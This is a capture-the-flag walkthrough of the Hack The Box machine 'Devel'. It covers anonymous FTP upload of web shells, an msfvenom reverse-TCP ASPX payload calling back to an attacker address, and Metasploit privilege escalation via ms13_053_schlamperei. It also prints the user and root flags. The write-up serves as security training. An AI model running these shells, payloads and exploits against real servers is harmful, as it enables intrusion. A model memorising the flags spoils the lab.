>[!tldr] Devel is a #easy #Windows machine, demonstrates the security risks associated with some default program configurations. It is a beginner-level machine which can be completed using publicly available exploits.

# Guided Mode

## Task 1. `What is the name of the service is running on TCP port 21 on the target machine?`
1. I used nmap `-sCV -p21`
```shell
❯ nmap -sCV -p21 -Pn 10.129.110.71
<SNIP>
PORT   STATE SERVICE VERSION
21/tcp open  ftp     Microsoft ftpd
| ftp-syst:
|_  SYST: Windows_NT
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| 03-18-17  01:06AM       <DIR>          aspnet_client
| 03-17-17  04:37PM                  689 iisstart.htm
|_03-17-17  04:37PM               184946 welcome.png
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```
- **Task 1:** `Microsoft ftpd`

## Task 2. `Which basic FTP command can be used to upload a single file onto the server?`
- This can be found in the FTP manual
- **Task 2:** `put`

## Task 3. `Are files put into the FTP root available via the webserver?`
1. To test this I will login as `anonymous`
```shell
❯ ftp 10.129.110.71
Connected to 10.129.110.71.
220 Microsoft FTP Service
Name (10.129.110.71:gurt): anonymous
331 Anonymous access allowed, send identity (e-mail name) as password.
Password:
230 User logged in.
Remote system type is Windows_NT.
ftp> dir
200 PORT command successful.
125 Data connection already open; Transfer starting.
03-18-17  01:06AM       <DIR>          aspnet_client
03-17-17  04:37PM                  689 iisstart.htm
03-17-17  04:37PM               184946 welcome.png
```

2. Then I will use `put` and upload a reverse shell and `p0wny` (standard reverse shell payloads. Note that any file can be uploaded I just wanted to be proactive)
```shell
ftp> put p0wny.php
200 PORT command successful.
125 Data connection already open; Transfer starting.
226 Transfer complete.
20926 bytes sent in 0.0060 seconds (3.3354 Mbytes/s)

ftp> put php-reverse-shell.php
200 PORT command successful.
125 Data connection already open; Transfer starting.
226 Transfer complete.
5686 bytes sent in 0.0055 seconds (1017.2625 kbytes/s)

ftp> dir
200 PORT command successful.
125 Data connection already open; Transfer starting.
03-18-17  01:06AM       <DIR>          aspnet_client
03-17-17  04:37PM                  689 iisstart.htm
12-03-26  09:34PM                20926 p0wny.php
12-03-26  09:34PM                 5686 php-reverse-shell.php
03-17-17  04:37PM               184946 welcome.png
```
- **Task 3:** `yes`

## Task 4. `What file extension is executed as a script on this webserver? Don't include the ..`
1. With a quick web search of "what file extension does aspnet use" I found the answer
	- **Answer 4:** `aspx`

## Task 5. `Which metasploit reconnaissance module can be used to list possible privilege escalation paths on a compromised system?`
1. This one is a more general metasploit question, but I will show the steps in `msfconsole` to find the answer
```shell
msf > use post/multi/recon

Matching Modules
================

   #  Full Name                                  Disclosure Date  Rank    Check  Name
   -  ---------                                  ---------------  ----    -----  ----
   0  post/multi/recon/multiport_egress_traffic  .                normal  No     Generate TCP/UDP Outbound Traffic On Multiple Ports
   1  post/multi/recon/local_exploit_suggester   .                normal  No     Multi Recon Local Exploit Suggester
```
- **Task 5.** `local_exploit_suggester`

## User Flag 
1. Since we can upload to FTP we should make a payload with `msfvenom` (*I actually used a helper to make the command from https://www.revshells.com/*)
```shell
❯ msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.14.108 LPORT=4444 -f aspx -o rev_tcp.aspx
```

2. Then I uploaded this via FTP
```shell
ftp> put rev_tcp.aspx
200 PORT command successful.
125 Data connection already open; Transfer starting.
226 Transfer complete.
2911 bytes sent in 0.0001 seconds (37.2747 Mbytes/s)
```

3. Then I setup `msfconsole` and ran this module to talk to the reverse shell
```shell
msf > windows/meterpreter/reverse_tcp
[-] Unknown command: windows/meterpreter/reverse_tcp. Run the help command for more details.
This is a module we can load. Do you want to use windows/meterpreter/reverse_tcp? [y/N]   y
msf payload(windows/meterpreter/reverse_tcp) > show options

Module options (payload/windows/meterpreter/reverse_tcp):

   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   EXITFUNC  process          yes       Exit technique (Accepted: '', seh, thread, process, none)
   LHOST                      yes       The listen address (an interface may be specified)
   LPORT     4444             yes       The listen port
```
- *After I got access I learned I can't access babis*
```shell
c:\Users>cd babis
cd babis
Access is denied.
```

4. Now we can use Task 5 module for privilege escalation
```shell
msf post(multi/recon/local_exploit_suggester) > run
[*] 10.129.110.72 - Collecting local exploits for x86/windows...
[*] 10.129.110.72 - 268 exploit checks are being tried...
[+] 10.129.110.72 - exploit/windows/local/bypassuac_comhijack: The target appears to be vulnerable. Windows 7 appears vulnerable
[+] 10.129.110.72 - exploit/windows/local/bypassuac_eventvwr: The target appears to be vulnerable. Version Windows 7 appears vulnerable
<SNIP>
[+] 10.129.110.72 - exploit/windows/local/ms13_053_schlamperei: The target appears to be vulnerable. Revision 16385 appears vulnerable
[+] 10.129.110.72 - exploit/windows/local/ms13_081_track_popup_menu: The target appears to be vulnerable. Revision 16385 appears vulnerable
[+] 10.129.110.72 - exploit/windows/local/ms14_058_track_popup_menu: The target appears to be vulnerable. Revision 16385 appears vulnerable
<SNIP>
[+] 10.129.110.72 - exploit/windows/local/ms15_051_client_copy_image: The target appears to be vulnerable. Revision 16385 appears vulnerable
<SNIP>
[+] 10.129.110.72 - exploit/windows/local/ms16_075_reflection: The target appears to be vulnerable. Target appears vulnerable
[+] 10.129.110.72 - exploit/windows/local/ms16_075_reflection_juicy: The target appears to be vulnerable. Version Windows 7 appears vulnerable
[+] 10.129.110.72 - exploit/windows/local/ntusermndragover: The target appears to be vulnerable. Revision 16385 appears vulnerable
[+] 10.129.110.72 - exploit/windows/local/ppr_flatten_rec: The target appears to be vulnerable. Revision 16385 appears vulnerable
[+] 10.129.110.72 - exploit/windows/persistence/bits: The target is vulnerable. Likely exploitable
[-] 10.129.110.72 - Post interrupted by the console user
[*] Post module execution completed
```
- `exploit/windows/local/bypassuac_comhijack` -> Failed
- `exploit/windows/local/bypassuac_eventvwr` -> Failed
- `exploit/windows/local/ms13_053_schlamperei` -> SUCCESS

5. Then I opened the new session and read the user.txt file
```shell
msf payload(windows/meterpreter/reverse_tcp) > sessions -i 2
[*] Starting interaction with 2...

meterpreter > shell
Process 4036 created.
Channel 1 created.
Microsoft Windows [Version 6.1.7600]
Copyright (c) 2009 Microsoft Corporation.  All rights reserved.

C:\Windows\system32>type \Users\babis\Desktop\user.txt
type \Users\babis\Desktop\user.txt
56cefe20123ec8aa8ebffa7262aa82ff
```

## Root Flag
1. In the previous section we got root access, and since I know what the directory structure looks like I can quickly get the root flag
```shell
C:\Windows\system32>type \Users\Administrator\Desktop\root.txt
type \Users\Administrator\Desktop\root.txt
3dc8bc300f95245e5630bd7cf6f7b5b9
```
